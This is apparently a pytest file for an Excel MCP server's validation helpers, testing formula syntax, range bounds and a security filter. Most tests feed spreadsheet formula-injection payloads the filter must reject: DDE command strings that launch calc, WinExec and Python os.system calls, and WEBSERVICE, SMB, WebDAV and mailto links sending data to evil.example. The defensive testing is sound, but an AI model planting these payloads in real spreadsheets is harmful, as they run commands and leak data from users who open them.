"""Direct branch coverage for shared workbook validation helpers."""

from __future__ import annotations

import time

import openpyxl

from excel_mcp.core.calculations import validate_formula_in_cell_operation
from excel_mcp.core.data import (
    validate_range_bounds,
    validate_range_in_sheet_operation,
)
from excel_mcp.utils.validation_utils import (
    MAX_FORMULA_LENGTH,
    mask_formula_string_literals,
    validate_cell_value_secure,
    validate_formula,
    validate_formula_secure,
)


def workbook_path(tmp_path):
    path = tmp_path / "validation-utils.xlsx"
    workbook = openpyxl.Workbook()
    sheet = workbook.active
    sheet.title = "Data"
    sheet["A1"] = "Header"
    sheet["B2"] = 42
    workbook.save(path)
    return path


def test_validate_formula_rejects_missing_prefix_and_parentheses() -> None:
    assert validate_formula("SUM(A1)")[0] is False
    assert validate_formula("=SUM(A1")[0] is False
    assert validate_formula("=SUM(A1))")[0] is False


def test_validate_formula_rejects_unsafe_functions() -> None:
    valid, message = validate_formula("=INDIRECT(A1)")
    assert valid is False
    assert "Unsafe function" in message


def test_validate_formula_accepts_balanced_formula() -> None:
    assert validate_formula("=SUM(A1:A2)") == (True, "Formula is valid")


def test_mask_formula_string_literals_handles_escaped_and_unterminated_quotes() -> None:
    assert mask_formula_string_literals("=SUM(A1:A2)") == "=SUM(A1:A2)"
    assert mask_formula_string_literals('=IF(A1>0,"Open (9am)","Closed")') == (
        '=IF(A1>0,"","")'
    )
    assert mask_formula_string_literals('="Say ""open (now)""" & A1') == '="" & A1'
    assert mask_formula_string_literals('="unterminated & open(A1)') == (
        '="unterminated & open(A1)'
    )


def test_validate_formula_secure_allows_benign_quoted_text_literals() -> None:
    for formula in (
        '="Open (9am-5pm)"',
        '=IF(A1>0, "Open (New)", "Closed | Done!")',
        '=IF(A1>0, "Say ""Open (Now)""", "ok")',
        '=IF(A1>0, "CALL(support)", "ok")',
        '=IF(A1>0, "eval(1) and os.path", "ok")',
    ):
        ok, msg = validate_formula_secure(formula)
        assert ok is True, f"Expected benign quoted formula to pass {formula}: {msg}"


def test_validate_formula_secure_blocks_escaped_quote_breakouts_urls_and_dde() -> None:
    for payload in (
        '="safe""" & CALL("kernel32","WinExec")',
        '="safe""" & open(A1)',
        '="unterminated & open(A1)',
        '="http://evil.example/exfil"',
        '="https://evil.example/exfil"',
        '="\\\\evil\\share\\a.xlsx"',
        "=cmd|'/C calc'!A0",
        '=msexc|"/C calc"!A0',
        '=_xlfn.CALL("lib","fn")',
        '=WEBSERVICE("https://evil.example")',
    ):
        ok, _ = validate_formula_secure(payload)
        assert ok is False, f"Expected security rejection for {payload}"


def test_validate_formula_operation_reports_invalid_inputs(tmp_path) -> None:
    path = workbook_path(tmp_path)
    assert (
        validate_formula_in_cell_operation(str(path), "Data", "0A", "=SUM(A1)")[
            "status"
        ]
        == "error"
    )
    assert (
        validate_formula_in_cell_operation(str(path), "Missing", "A1", "=SUM(A1)")[
            "status"
        ]
        == "error"
    )
    assert (
        validate_formula_in_cell_operation(str(path), "Data", "A1", "SUM(A1)")["status"]
        == "error"
    )


def test_validate_formula_operation_accepts_valid_formula(tmp_path) -> None:
    result = validate_formula_in_cell_operation(
        str(workbook_path(tmp_path)), "Data", "A1", "=SUM(A1:B2)"
    )
    assert result["status"] == "success"
    assert result["valid"] is True


def test_validate_range_operation_reports_bounds_and_success(tmp_path) -> None:
    path = workbook_path(tmp_path)
    valid = validate_range_in_sheet_operation(str(path), "Data", "A1", "B2")
    assert valid["status"] == "success"
    assert valid["extends_beyond_data"] is False
    assert (
        validate_range_in_sheet_operation(str(path), "Data", "Z1")["status"] == "error"
    )
    assert (
        validate_range_in_sheet_operation(str(path), "Missing", "A1")["status"]
        == "error"
    )


def test_validate_range_bounds_checks_each_dimension(tmp_path) -> None:
    sheet = openpyxl.Workbook().active
    sheet["A1"] = "x"
    assert validate_range_bounds(sheet, 1, 1, 1, 1)[0] is True
    assert validate_range_bounds(sheet, 0, 1)[0] is False
    assert validate_range_bounds(sheet, 1, 0)[0] is False
    assert validate_range_bounds(sheet, 2, 1)[0] is False
    assert validate_range_bounds(sheet, 1, 2)[0] is False
    assert validate_range_bounds(sheet, 1, 1, 0, 1)[0] is False
    assert validate_range_bounds(sheet, 1, 1, 1, 0)[0] is False


def test_validate_formula_secure_blocks_expanded_dangerous_and_unsafe_functions() -> (
    None
):
    blocked_formulas = (
        "=PY(\"import os; os.system('id')\")",
        '=_xlfn.PY("1+1")',
        '=COPILOT("summarize", A1:A10)',
        '=_xlfn.COPILOT("leak", A1)',
        '=TRANSLATE(A1, "en", "es")',
        "=DETECTLANGUAGE(A1)",
        '=STOCKHISTORY("MSFT", TODAY()-7)',
        '=CUBEVALUE("ThisWorkbookDataModel", "[Measures].[Sales]")',
        '=CUBEMEMBER("conn", "[Time].[2026]")',
        '=CUBEKPIMEMBER("conn", "KPI", 1)',
        '=CUBEMEMBERPROPERTY("conn", "[M]", "Prop")',
        '=CUBERANKEDMEMBER("conn", "[S]", 1)',
        '=CUBESET("conn", "[S]")',
        "=CUBESETCOUNT(A1)",
        '=_xlfn.CUBEVALUE("conn", "[M]")',
        '=CUBECUSTOM("conn")',
        '=INFO("directory")',
        '=CELL("filename", A1)',
        '=EUROCONVERT(100, "DEM", "EUR")',
        '=FOPEN("C:\\secret.txt", 1)',
        '=FWRITE(1, "data")',
        '=FILES("C:\\*")',
        "=GET.WORKSPACE(1)",
        "=GET.DOCUMENT(1)",
        "=GET.WORKBOOK(1)",
        "=GET.CELL(1, A1)",
    )
    for formula in blocked_formulas:
        ok, msg = validate_formula_secure(formula)
        assert ok is False, f"Expected validate_formula_secure rejection for {formula}"
        assert msg
        assert validate_formula(formula)[0] is False
        assert validate_cell_value_secure(formula)[0] is False


def test_validate_formula_and_cell_value_block_external_refs_and_bracketed_unc() -> (
    None
):
    blocked_refs = (
        "=[Book1.xlsx]Sheet1!A1",
        "='[Book1.xlsx]Sheet1'!A1",
        "='[Book1.xlsx]Sheet 1'!A1:B10",
        "='C:\\Users\\victim\\[secret.xlsx]Sheet1'!A1",
        "=[1]Sheet1!A1",
        "=SUM([other.xlsx]Sheet1!A1:A10)",
        "=[Book1.xlsx]!DefinedName",
        "='[Book1.xlsx]O''Brien'!A1",
        "=[//evil.example/share/a.xlsx]Sheet1!A1",
        "='[//evil.example/share/a.xlsx]Sheet1'!A1",
        "=[\\/evil.example/share/a.xlsx]Sheet1!A1",
        '="[//evil.example/share/a.xlsx]"',
    )
    for formula in blocked_refs:
        ok, _ = validate_formula_secure(formula)
        assert ok is False, f"Expected formula rejection for {formula}"
        for prefix in ("=", "+", "-", "@"):
            prefixed = prefix + formula.lstrip("=")
            ok_cell, _ = validate_cell_value_secure(prefixed)
            assert ok_cell is False, f"Expected cell rejection for {prefixed}"


def test_validate_formula_and_cell_value_block_extended_uri_schemes() -> None:
    uri_payloads = (
        "smb://evil.example/share/payload.xlsx",
        "dav://evil.example/webdav/data",
        "davs://evil.example/webdav/data",
        "ms-excel:ofe|u|https://evil.example/a.xlsx",
        "ms-word:ofe|u|https://evil.example/a.docx",
        "mhtml:http://evil.example/page.mht",
        "ldap://evil.example/dc=corp,dc=local",
        "mailto:attacker@evil.example?subject=leak",
        "https://evil.example/exfil",
    )
    for uri in uri_payloads:
        formula = f'="{uri}"'
        assert validate_formula_secure(formula)[0] is False, (
            f"Expected formula rejection for {formula}"
        )
        for prefix in ("+", "-", "@"):
            for candidate in (f"{prefix}{uri}", f"{prefix} {uri}", f'{prefix}"{uri}"'):
                ok, _ = validate_cell_value_secure(candidate)
                assert ok is False, f"Expected cell rejection for {candidate}"


def test_validate_cell_value_blocks_multipipe_dde_and_operator_spaced_calls() -> None:
    blocked_values = (
        "+foo|bar|baz!A0",
        "-a|b|c!d",
        "@prog|arg1|arg2!item",
        "+cmd|'/C calc'|extra!A0",
        '+A1<CALL ("lib","fn")',
        '-A1>EXEC ("calc")',
        '+1+@CALL ("lib","fn")',
        '@CALL ("lib","fn")',
        '+A1 < WEBSERVICE ("http://evil.example")',
        '-A1 > PY ("1+1")',
        '+1+@ _xlfn.COPILOT ("prompt")',
        '+1+@CUBEVALUE ("conn","[M]")',
        "-A1<GET.WORKSPACE (1)",
    )
    for value in blocked_values:
        ok, _ = validate_cell_value_secure(value)
        assert ok is False, f"Expected cell value rejection for {value}"


def test_legitimate_formulas_structured_refs_and_prose_remain_allowed() -> None:
    allowed_formulas = (
        "=SUM(A1:A10)",
        "=IF(A1>0, AVERAGE(B1:B10), 0)",
        "=VLOOKUP(A1, Sheet2!A1:B10, 2, FALSE)",
        "=SUM('Sheet 1'!A1:A10)",
        "=SUM(Table1[Amount])",
        "=Table1[@Price]*Table1[@Qty]",
        "=IF(Table1[A]>0, Sheet2!B1, 0)",
        "=IF(Table1[A]>0, 'Sheet 2'!B1, 0)",
        '="Hello [world]!"',
        '="Email: user@example.com"',
    )
    for formula in allowed_formulas:
        ok, msg = validate_formula_secure(formula)
        assert ok is True, f"Expected valid formula {formula}: {msg}"
        assert validate_cell_value_secure(formula)[0] is True

    allowed_values = (
        "-50.25",
        "-100",
        "+1-800-555-0199",
        "+1 (555) 123-4567",
        "@alice",
        "+SUM(A1:A10)",
        "- Please call (555) 123-4567",
        "- Open (9am-5pm)",
        "- Status (WIP",
        "Normal text",
        "https://example.com",
        "mailto:user@example.com",
    )
    for value in allowed_values:
        ok, msg = validate_cell_value_secure(value)
        assert ok is True, f"Expected safe cell value {value!r}: {msg}"


def test_validation_regexes_avoid_catastrophic_backtracking() -> None:
    adversarial_inputs = (
        "=" + "'a" * (MAX_FORMULA_LENGTH // 2 - 2),
        "=" + "[" * (MAX_FORMULA_LENGTH - 2),
        "+" + "|" * (MAX_FORMULA_LENGTH - 2),
        "+" + "a < " * (MAX_FORMULA_LENGTH // 4 - 2),
    )
    start = time.perf_counter()
    for payload in adversarial_inputs:
        validate_formula_secure(payload)
        validate_cell_value_secure(payload)
    elapsed = time.perf_counter() - start
    assert elapsed < 1.0, f"Validation took too long ({elapsed:.3f}s), possible ReDoS"
